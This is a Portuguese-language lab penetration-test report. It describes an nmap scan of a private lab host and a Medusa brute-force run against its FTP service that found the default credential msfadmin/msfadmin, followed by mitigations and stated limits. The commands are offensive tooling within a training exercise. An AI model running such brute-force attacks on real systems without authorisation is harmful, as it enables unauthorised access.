# Relatório — FTP

**Estado:** resultado positivo registrado.  
**Data/hora visível nas capturas:** 17/12/2026, aproximadamente 08:31–08:40 (UTC-03:00).  
**Alvo de laboratório:** 192.168.56.102.

## 1. Reconhecimento

Foi registrada a execução:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

Serviços exibidos na captura:

| Porta | Serviço | Versão identificada |
|---|---|---|
| 21/tcp | FTP | vsftpd 2.3.4 |
| 22/tcp | SSH | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 80/tcp | HTTP | Apache httpd 2.2.8 (Ubuntu), DAV/2 |
| 139/tcp | NetBIOS/SMB | Samba smbd 3.X–4.X |
| 445/tcp | NetBIOS/SMB | Samba smbd 3.X–4.X |

O Nmap reportou o host como ativo.

## 2. Validação manual do FTP

A captura registra uma conexão FTP ao host e a resposta:

```text
220 (vsFTPd 2.3.4)
230 Login successful.
```

O acesso manual foi realizado com o usuário de laboratório `msfadmin`. A senha digitada não aparece legível na captura; a evidência posterior do Medusa registra a combinação encontrada.

## 3. Teste com Medusa

Comando registrado na captura:

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas_fracas.txt -M ftp -t 6
```

Parâmetros:

- `-h`: host de laboratório.
- `-U`: arquivo com nomes de usuários.
- `-P`: arquivo com senhas candidatas.
- `-M ftp`: módulo FTP.
- `-t 6`: seis tarefas/threads simultâneas.

A saída mostra cinco usuários e seis senhas, totalizando 30 combinações candidatas.

## 4. Resultado observado

A saída do Medusa contém:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

**Conclusão limitada à evidência:** o Medusa identificou uma combinação válida para o serviço FTP do host de laboratório: usuário `msfadmin` e senha `msfadmin`.

## 5. Interpretação

O resultado demonstra o risco de credenciais fracas ou padrão em serviços expostos. Uma senha simples e reutilizada pode permitir autenticação não autorizada quando não existem controles adicionais.

## 6. Mitigações recomendadas

- Substituir credenciais padrão por senhas fortes e únicas.
- Desabilitar contas que não sejam necessárias.
- Restringir FTP à rede de administração ou substituí-lo por SFTP/FTPS conforme a necessidade.
- Aplicar limitação de tentativas, atrasos e bloqueios proporcionais.
- Monitorar falhas e sucessos de autenticação.
- Restringir o serviço por firewall e segmentação de rede.

## 7. Evidências

As capturas correspondentes devem ser armazenadas em `images/ftp/`. A saída integral do Medusa ainda não foi anexada como arquivo de texto; por enquanto, o resultado está documentado a partir das capturas recebidas.

## 8. Limitações

Este relatório não comprova exploração de outros serviços, acesso a arquivos, persistência ou impacto além da autenticação FTP observada.
